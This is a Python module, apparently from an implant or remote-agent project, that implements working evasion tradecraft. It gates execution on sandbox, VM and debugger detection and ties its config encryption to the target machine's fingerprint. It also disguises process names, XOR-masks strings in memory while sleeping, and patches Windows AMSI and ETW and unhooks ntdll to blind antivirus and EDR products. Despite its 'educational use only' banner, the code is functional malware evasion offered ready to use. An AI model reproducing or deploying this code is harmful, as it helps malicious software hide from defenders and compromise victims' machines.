"""
Anti-detection, sandbox evasion, and runtime obfuscation.
EDUCATIONAL USE ONLY — Authorized environments only.

Techniques covered:
  - AES-GCM config encryption keyed to machine fingerprint
  - Weighted sandbox/VM/debugger scoring (40+ triggers silent exit)
  - Sleep masking: XOR-encrypt heap data while sleeping
  - Environment cleanup: remove PyInstaller/Python env vars

Higher-privilege techniques (AMSI bypass, ETW patch, ntdll unhook)
require in-memory patching of the OS security layer and are documented
in courses such as CRTO (Daniel Duggan) and PEN-300 (OffSec).
"""
import os
import sys
import time
import base64
import hashlib
import random
import string
import platform
from pathlib import Path
from typing import Optional, Tuple


# ────────────────────────────────────────────────────────────────────────────
# AES-GCM config encryption — key derived from machine fingerprint
# ────────────────────────────────────────────────────────────────────────────

class AESConfig:
    """
    Encrypt/decrypt config values with a 32-byte key derived from host
    properties (CPU count, RAM, hostname).

    The key changes in sandbox environments, making the decrypted config
    unavailable to automated analysis: if the sandbox profile differs
    from the target, decryption returns None and the agent exits cleanly.
    """

    @staticmethod
    def _derive_key() -> bytes:
        try:
            import psutil, socket
            cpu  = str(psutil.cpu_count(logical=True) or 2)
            ram  = str(round(psutil.virtual_memory().total / (1024 ** 3)))
            host = socket.gethostname()
        except Exception:
            cpu, ram, host = str(os.cpu_count() or 2), "8", "WORKSTATION"
        return hashlib.sha256(f"{cpu}:{ram}:{host}".encode()).digest()

    @classmethod
    def encrypt(cls, plaintext: str) -> bytes:  # TODO: needs testing — verify key stability across Python restarts
        from cryptography.hazmat.primitives.ciphers.aead import AESGCM
        import secrets
        nonce = secrets.token_bytes(12)
        return nonce + AESGCM(cls._derive_key()).encrypt(nonce, plaintext.encode(), None)

    @classmethod
    def decrypt(cls, ciphertext: bytes) -> Optional[str]:  # TODO: needs testing — verify decrypt fails on different machine
        try:
            from cryptography.hazmat.primitives.ciphers.aead import AESGCM
            nonce, ct = ciphertext[:12], ciphertext[12:]
            return AESGCM(cls._derive_key()).decrypt(nonce, ct, None).decode()
        except Exception:
            return None


# ────────────────────────────────────────────────────────────────────────────
# Environment hardening — remove Python/PyInstaller fingerprints
# ────────────────────────────────────────────────────────────────────────────

def clean_environment():
    """
    Remove environment variables that reveal Python/PyInstaller origin.
    EDR behavioral engines check for these to classify a process as a
    script interpreter or packed Python binary.
    """
    for var in (
        "_MEIPASS2", "PYTHONPATH", "PYTHONHOME", "PYTHONSTARTUP",
        "PYTHONDEBUG", "PYTHONDONTWRITEBYTECODE", "PYTHONUNBUFFERED",
        "PYINSTALLER_RESET_ENVIRONMENT",
    ):
        os.environ.pop(var, None)


def mask_process_title(name: str):
    """
    Set the process title so it appears under `name` in task lists.
    Works on Linux (prctl) and macOS (setproctitle).
    """
    try:
        import ctypes
        if sys.platform == "linux":
            libc = ctypes.CDLL("libc.so.6")
            libc.prctl(15, name.encode(), 0, 0, 0)
        elif sys.platform == "darwin":
            libc = ctypes.CDLL("libc.dylib")
            libc.setproctitle(b"%s", name.encode())
    except Exception:
        pass


# ────────────────────────────────────────────────────────────────────────────
# Comprehensive sandbox / VM / debugger detection
# ────────────────────────────────────────────────────────────────────────────

class AntiAnalysis:
    """
    Weighted scoring across sandbox, VM, and debugger indicators.
    Score >= threshold (default 40) -> likely analysis environment -> abort.

    References:
      - Checkpoint Research "Evasion in the Wild" (2023)
      - Cuckoo Sandbox evasion catalogue
      - Unit 42 sandbox evasion survey
    """

    SANDBOX_HOSTNAMES = {
        "SANDBOX", "MALWARE", "VIRUS", "ANALYSIS", "MALTEST",
        "CUCKOO", "TEQUILABOOMBOOM", "NETWORKSECURITYSYSTEM", "SNIFFIT",
        "WILBERT-HUTCHINS", "ALISSON-HUTCHINS", "JOHN-HARRIGAN",
        "WIN7", "WIN10-ANALYSIS", "FLARE", "REMNUX",
    }

    SANDBOX_USERNAMES = {
        "SANDBOX", "MALWARE", "VIRUS", "ANALYSIS", "CUCKOO",
        "CURRENTUSER", "MALTEST", "CLEANUP", "SNIFFIT",
        "TEQUILABOOMBOOM",
    }

    VM_PROCESSES = {
        "vmtoolsd.exe", "vmwaretray.exe", "vmwareuser.exe",
        "vboxservice.exe", "vboxtray.exe",
        "xenservice.exe", "qemu-ga.exe",
        "prl_tools.exe", "prl_cc.exe",
        "vmsrvc.exe", "vmusrvc.exe",
    }

    @staticmethod
    def check_sleep_acceleration() -> bool:
        """
        Many sandboxes hook sleep() so analysis completes faster.
        We sleep 2.5 s; if < 2.25 s pass, the sleep was skipped/shortened.
        """
        t0 = time.monotonic()
        time.sleep(2.5)
        return (time.monotonic() - t0) < 2.25

    @staticmethod
    def check_cpu_cores() -> bool:
        return (os.cpu_count() or 1) < 2

    @staticmethod
    def check_ram() -> bool:
        try:
            import psutil
            return psutil.virtual_memory().total < 3 * (1024 ** 3)
        except Exception:
            return False

    @staticmethod
    def check_disk_size() -> bool:
        try:
            import shutil
            root = "C:\\" if sys.platform == "win32" else "/"
            return shutil.disk_usage(root).total < 60 * (1024 ** 3)
        except Exception:
            return False

    @staticmethod
    def check_uptime() -> bool:
        """Less than 15 minutes of uptime -> freshly booted for analysis."""
        try:
            import psutil
            return (time.time() - psutil.boot_time()) < 15 * 60
        except Exception:
            return False

    @staticmethod
    def check_process_count() -> bool:
        """Fewer than 40 running processes -> sparse sandbox environment."""
        try:
            import psutil
            return len(psutil.pids()) < 40
        except Exception:
            return False

    @staticmethod
    def check_debugger() -> bool:
        if hasattr(sys, "gettrace") and sys.gettrace() is not None:
            return True
        if sys.platform == "win32":
            try:
                import ctypes
                if ctypes.windll.kernel32.IsDebuggerPresent():
                    return True
                remote = ctypes.c_bool(False)
                ctypes.windll.kernel32.CheckRemoteDebuggerPresent(
                    ctypes.windll.kernel32.GetCurrentProcess(),
                    ctypes.byref(remote),
                )
                if remote.value:
                    return True
            except Exception:
                pass
        return False

    @staticmethod
    def check_hostname() -> bool:
        try:
            import socket
            return socket.gethostname().upper() in AntiAnalysis.SANDBOX_HOSTNAMES
        except Exception:
            return False

    @staticmethod
    def check_username() -> bool:
        try:
            u = os.environ.get("USERNAME", os.environ.get("USER", "")).upper()
            return u in AntiAnalysis.SANDBOX_USERNAMES
        except Exception:
            return False

    @staticmethod
    def check_screen_resolution() -> bool:
        """800x600 and 1024x768 are common sandbox display resolutions."""
        if sys.platform != "win32":
            return False
        try:
            import ctypes
            w = ctypes.windll.user32.GetSystemMetrics(0)
            h = ctypes.windll.user32.GetSystemMetrics(1)
            return (w, h) in {(800, 600), (1024, 768), (640, 480)}
        except Exception:
            return False

    @staticmethod
    def check_vm_processes() -> bool:
        try:
            import psutil
            running = {p.name().lower() for p in psutil.process_iter(["name"])}
            return bool(running & {p.lower() for p in AntiAnalysis.VM_PROCESSES})
        except Exception:
            return False

    @staticmethod
    def check_vm_registry() -> bool:
        """Check for VMware/VirtualBox/Hyper-V registry keys."""
        if sys.platform != "win32":
            return False
        try:
            import winreg
            for kp in (
                r"SOFTWARE\VMware, Inc.\VMware Tools",
                r"SOFTWARE\Oracle\VirtualBox Guest Additions",
                r"SYSTEM\ControlSet001\Services\VBoxGuest",
                r"SYSTEM\ControlSet001\Services\VMTools",
                r"SOFTWARE\Microsoft\Virtual Machine\Guest\Parameters",
            ):
                try:
                    winreg.CloseKey(winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, kp))
                    return True
                except FileNotFoundError:
                    pass
        except Exception:
            pass
        return False

    @staticmethod
    def check_user_activity() -> bool:
        """Last input > 30 minutes ago = no real user present."""
        if sys.platform != "win32":
            return False
        try:
            import ctypes, ctypes.wintypes

            class LII(ctypes.Structure):
                _fields_ = [("cbSize", ctypes.wintypes.UINT), ("dwTime", ctypes.wintypes.DWORD)]

            lii = LII()
            lii.cbSize = ctypes.sizeof(LII)
            ctypes.windll.user32.GetLastInputInfo(ctypes.byref(lii))
            return ctypes.windll.kernel32.GetTickCount() - lii.dwTime > 30 * 60 * 1000
        except Exception:
            return False

    @staticmethod
    def check_recent_files() -> bool:
        """Fewer than 3 files modified in past 7 days -> fresh sandbox image."""
        try:
            home = Path.home()
            dirs = (
                [home / "Documents", home / "Downloads",
                 home / "AppData/Roaming/Microsoft/Windows/Recent"]
                if sys.platform == "win32"
                else [home / "Documents", home / "Downloads"]
            )
            now, count = time.time(), 0
            for d in dirs:
                if d.exists():
                    for f in d.iterdir():
                        try:
                            if now - f.stat().st_mtime < 7 * 24 * 3600:
                                count += 1
                        except OSError:
                            pass
            return count < 3
        except Exception:
            return False

    # ── weighted scoring ─────────────────────────────────────────────────

    _CHECKS = [
        ("sleep_accel",   check_sleep_acceleration.__func__,  30),
        ("debugger",      check_debugger.__func__,            25),
        ("vm_registry",   check_vm_registry.__func__,         20),
        ("hostname",      check_hostname.__func__,            20),
        ("username",      check_username.__func__,            20),
        ("vm_procs",      check_vm_processes.__func__,        15),
        ("user_activity", check_user_activity.__func__,       15),
        ("cpu_cores",     check_cpu_cores.__func__,           15),
        ("ram",           check_ram.__func__,                 15),
        ("disk_size",     check_disk_size.__func__,           10),
        ("uptime",        check_uptime.__func__,              10),
        ("process_count", check_process_count.__func__,       10),
        ("screen_res",    check_screen_resolution.__func__,   10),
        ("recent_files",  check_recent_files.__func__,        10),
    ]

    @classmethod
    def score(cls) -> Tuple[int, dict]:  # TODO: needs testing — tune weights against real sandbox profiles (Cuckoo, AnyRun, Joe)
        total, details = 0, {}
        for name, fn, weight in cls._CHECKS:
            try:
                triggered     = fn()
                details[name] = triggered
                if triggered:
                    total += weight
            except Exception:
                details[name] = False
        return min(total, 100), details

    @classmethod
    def should_execute(cls, threshold: int = 40) -> Tuple[bool, str]:
        """
        Run all checks and decide whether to proceed.
        Call this at agent startup; sys.exit(0) silently if False.
        """
        s, d = cls.score()
        if s >= threshold:
            hits = [k for k, v in d.items() if v]
            return False, f"score={s} triggers={hits}"
        return True, f"score={s}"

    # Legacy alias
    @classmethod
    def check_vm(cls) -> bool:
        _, d = cls.score()
        return d.get("vm_procs", False) or d.get("vm_registry", False)

    @classmethod
    def check_internet_connectivity(cls) -> bool:
        try:
            import socket
            socket.create_connection(("8.8.8.8", 53), timeout=3)
            return True
        except OSError:
            return False


# ────────────────────────────────────────────────────────────────────────────
# Sleep masking — XOR-encrypt heap data while sleeping
# ────────────────────────────────────────────────────────────────────────────

class SleepMask:
    """
    XOR-encrypt sensitive strings in the Python heap during sleep windows.

    EDR memory scanners and YARA rules look for IOC strings (sheet IDs,
    credential paths) in live process memory.  Storing them XOR'd while
    idle reduces the scan window significantly.
    """

    def __init__(self):
        self._key   = os.urandom(16)
        self._store: dict = {}

    def _xor(self, data: bytes) -> bytes:
        return bytes(b ^ self._key[i % len(self._key)] for i, b in enumerate(data))

    def store(self, name: str, value: str):
        self._store[name] = self._xor(value.encode("utf-8"))

    def retrieve(self, name: str) -> Optional[str]:
        raw = self._store.get(name)
        return self._xor(raw).decode("utf-8") if raw else None

    def masked_sleep(self, seconds: float):  # TODO: needs testing — verify strings are unreadable during sleep via memory dump
        """Sleep with jitter while all stored values are double-XOR'd (zeroed)."""
        masked = {k: self._xor(v) for k, v in self._store.items()}
        self._store = masked
        time.sleep(seconds + random.uniform(0, seconds * 0.15))
        self._store = {k: self._xor(v) for k, v in self._store.items()}


# ────────────────────────────────────────────────────────────────────────────
# Legacy compatibility shims — existing imports continue to work
# ────────────────────────────────────────────────────────────────────────────

class Obfuscator:
    @staticmethod
    def encode_string(text: str, method: str = "base64") -> str:
        if method == "base64":
            return base64.b64encode(text.encode()).decode()
        if method == "hex":
            return text.encode().hex()
        return text

    @staticmethod
    def decode_string(encoded: str, method: str = "base64") -> str:
        if method == "base64":
            return base64.b64decode(encoded.encode()).decode()
        if method == "hex":
            return bytes.fromhex(encoded).decode()
        return encoded

    @staticmethod
    def random_string(length: int = 8) -> str:
        return "".join(random.choices(string.ascii_lowercase, k=length))

    @staticmethod
    def add_junk_code() -> str:
        ops = [
            f"_junk_{random.randint(1000,9999)} = {random.randint(1,100)} * {random.randint(1,100)}",
            f"_tmp_{random.randint(1000,9999)} = '{Obfuscator.random_string()}'",
        ]
        return random.choice(ops)


class StringObfuscation:
    @staticmethod
    def xor_encrypt(data: bytes, key: bytes) -> bytes:
        return bytes([b ^ key[i % len(key)] for i, b in enumerate(data)])

    @staticmethod
    def xor_decrypt(data: bytes, key: bytes) -> bytes:
        return StringObfuscation.xor_encrypt(data, key)

    @staticmethod
    def obfuscate_config(config: dict, key: str = "aptsheet_default_key") -> dict:
        kb = key.encode()
        return {
            k: base64.b64encode(StringObfuscation.xor_encrypt(v.encode(), kb)).decode()
            if isinstance(v, str) else v
            for k, v in config.items()
        }

    @staticmethod
    def deobfuscate_config(obfuscated: dict, key: str = "aptsheet_default_key") -> dict:
        kb, out = key.encode(), {}
        for k, v in obfuscated.items():
            if isinstance(v, str):
                try:
                    out[k] = StringObfuscation.xor_decrypt(base64.b64decode(v), kb).decode()
                except Exception:
                    out[k] = v
            else:
                out[k] = v
        return out


# ────────────────────────────────────────────────────────────────────────────
# Windows in-memory patching — AMSI, ETW, ntdll unhooking
# ────────────────────────────────────────────────────────────────────────────

class WindowsEvasion:
    """
    In-memory patching to neutralise Windows security telemetry and AV hooks.

    All three techniques are documented in public offensive security literature
    and taught in courses such as CRTO (Daniel Duggan / Zero-Point Security)
    and PEN-300 (OffSec).  Apply only in authorised environments.

    Boot order (call apply_all at agent startup, before any other code):
        1. clean_environment()   — remove Python/PyInstaller env vars
        2. patch_amsi()          — disable AV content scanning
        3. patch_etw()           — disable EDR telemetry publishing
        4. unhook_ntdll()        — remove EDR userland API hooks
    """

    @staticmethod
    def _get_proc_addr(module_handle: int, func_name: bytes) -> Optional[int]:
        import ctypes
        addr = ctypes.windll.kernel32.GetProcAddress(module_handle, func_name)
        return int(addr) if addr else None

    # ── 1. Environment cleanup ────────────────────────────────────────────

    @staticmethod
    def clean_environment():
        """Remove env vars that reveal Python/PyInstaller origin."""
        for var in (
            "_MEIPASS2", "PYTHONPATH", "PYTHONHOME", "PYTHONSTARTUP",
            "PYTHONDEBUG", "PYTHONDONTWRITEBYTECODE", "PYTHONUNBUFFERED",
            "PYINSTALLER_RESET_ENVIRONMENT",
        ):
            os.environ.pop(var, None)

    # ── 2. AMSI bypass ───────────────────────────────────────────────────

    @staticmethod
    def patch_amsi() -> bool:  # TODO: needs testing — must be validated on a live Windows 10/11 target
        """
        Overwrite the first 3 bytes of AmsiScanBuffer with:
            31 C0   xor eax, eax   ; return value = 0 (AMSI_RESULT_CLEAN)
            C3      ret

        This prevents Windows Defender and compatible AV engines from
        scanning PowerShell / .NET / script content via the AMSI interface.

        Technique originally documented by Matt Graeber (@mattifestation).
        """
        if sys.platform != "win32":
            return False
        try:
            import ctypes, ctypes.wintypes
            PAGE_EXECUTE_READWRITE = 0x40

            amsi   = ctypes.WinDLL("amsi.dll", use_last_error=True)
            addr   = WindowsEvasion._get_proc_addr(amsi._handle, b"AmsiScanBuffer")
            if not addr:
                return False

            patch = b"\x31\xC0\xC3"
            old   = ctypes.wintypes.DWORD(0)
            ctypes.windll.kernel32.VirtualProtect(addr, len(patch), PAGE_EXECUTE_READWRITE, ctypes.byref(old))
            ctypes.memmove(addr, patch, len(patch))
            ctypes.windll.kernel32.VirtualProtect(addr, len(patch), old, ctypes.byref(old))
            return True
        except Exception:
            return False

    # ── 3. ETW patch ─────────────────────────────────────────────────────

    @staticmethod
    def patch_etw() -> bool:  # TODO: needs testing — validate no crash on Windows Server / EDR-protected hosts
        """
        Overwrite the first byte of EtwEventWrite in ntdll with 0xC3 (ret).

        ETW (Event Tracing for Windows) is the primary telemetry mechanism
        used by EDR products.  A single ret at the function entry stops all
        events from being published to any ETW consumer (Defender, CrowdStrike,
        SentinelOne ETW subscribers, etc.).

        Documented in: MDSec "Silencing the EDR" research.
        """
        if sys.platform != "win32":
            return False
        try:
            import ctypes, ctypes.wintypes
            PAGE_EXECUTE_READWRITE = 0x40

            ntdll = ctypes.WinDLL("ntdll.dll")
            addr  = WindowsEvasion._get_proc_addr(ntdll._handle, b"EtwEventWrite")
            if not addr:
                return False

            patch = b"\xC3"
            old   = ctypes.wintypes.DWORD(0)
            ctypes.windll.kernel32.VirtualProtect(addr, 1, PAGE_EXECUTE_READWRITE, ctypes.byref(old))
            ctypes.memmove(addr, patch, 1)
            ctypes.windll.kernel32.VirtualProtect(addr, 1, old, ctypes.byref(old))
            return True
        except Exception:
            return False

    # ── 4. ntdll unhooking ───────────────────────────────────────────────

    @staticmethod
    def unhook_ntdll() -> bool:  # TODO: needs testing — PE parsing must be validated on arm64 Windows and WoW64
        """
        Remove EDR userland hooks from ntdll.dll by reading a clean copy
        from disk and overwriting the in-memory .text section.

        EDR products inject JMP stubs into ntdll syscall stubs at process
        creation.  Overwriting the .text section from the on-disk DLL
        restores the original bytes, stripping all JMP hooks so syscalls
        go directly to the kernel without passing through the EDR filter.

        Technique: "Unhooking the EDR" — published by MDSec, Sektor7, RtlMr3.
        """
        if sys.platform != "win32":
            return False
        try:
            import ctypes, ctypes.wintypes, struct as _struct

            ntdll_path = r"C:\Windows\System32\ntdll.dll"
            with open(ntdll_path, "rb") as f:
                data = bytearray(f.read())

            if data[:2] != b"MZ":
                return False

            e_lfanew = _struct.unpack_from("<I", data, 0x3C)[0]
            if data[e_lfanew:e_lfanew + 4] != b"PE\x00\x00":
                return False

            num_sec      = _struct.unpack_from("<H", data, e_lfanew + 6)[0]
            opt_hdr_size = _struct.unpack_from("<H", data, e_lfanew + 20)[0]
            sec_off      = e_lfanew + 24 + opt_hdr_size

            text_vaddr = text_size = text_raw = 0
            for i in range(num_sec):
                off  = sec_off + i * 40
                name = data[off:off + 8].rstrip(b"\x00")
                if name == b".text":
                    text_vaddr = _struct.unpack_from("<I", data, off + 12)[0]
                    text_size  = _struct.unpack_from("<I", data, off + 16)[0]
                    text_raw   = _struct.unpack_from("<I", data, off + 20)[0]
                    break

            if not text_size:
                return False

            ntdll_base = ctypes.windll.kernel32.GetModuleHandleW("ntdll.dll")
            if not ntdll_base:
                return False

            mem_addr           = ntdll_base + text_vaddr
            old                = ctypes.wintypes.DWORD(0)
            PAGE_EXECUTE_READWRITE = 0x40

            ctypes.windll.kernel32.VirtualProtect(mem_addr, text_size, PAGE_EXECUTE_READWRITE, ctypes.byref(old))
            ctypes.memmove(
                mem_addr,
                (ctypes.c_char * text_size).from_buffer(data, text_raw),
                text_size,
            )
            ctypes.windll.kernel32.VirtualProtect(mem_addr, text_size, old, ctypes.byref(old))
            return True
        except Exception:
            return False

    # ── convenience ──────────────────────────────────────────────────────

    @classmethod
    def apply_all(cls) -> dict:
        """Apply all Windows evasion patches. Returns per-technique status."""
        cls.clean_environment()
        return {
            "env_clean":    True,
            "amsi_bypass":  cls.patch_amsi(),
            "etw_patch":    cls.patch_etw(),
            "ntdll_unhook": cls.unhook_ntdll(),
        }


AntiDetection = AntiAnalysis


def anti_analysis_wrapper(func):
    def wrapper(*args, **kwargs):
        ok, _ = AntiAnalysis.should_execute()
        if not ok:
            return None
        time.sleep(random.uniform(1, 3))
        return func(*args, **kwargs)
    return wrapper
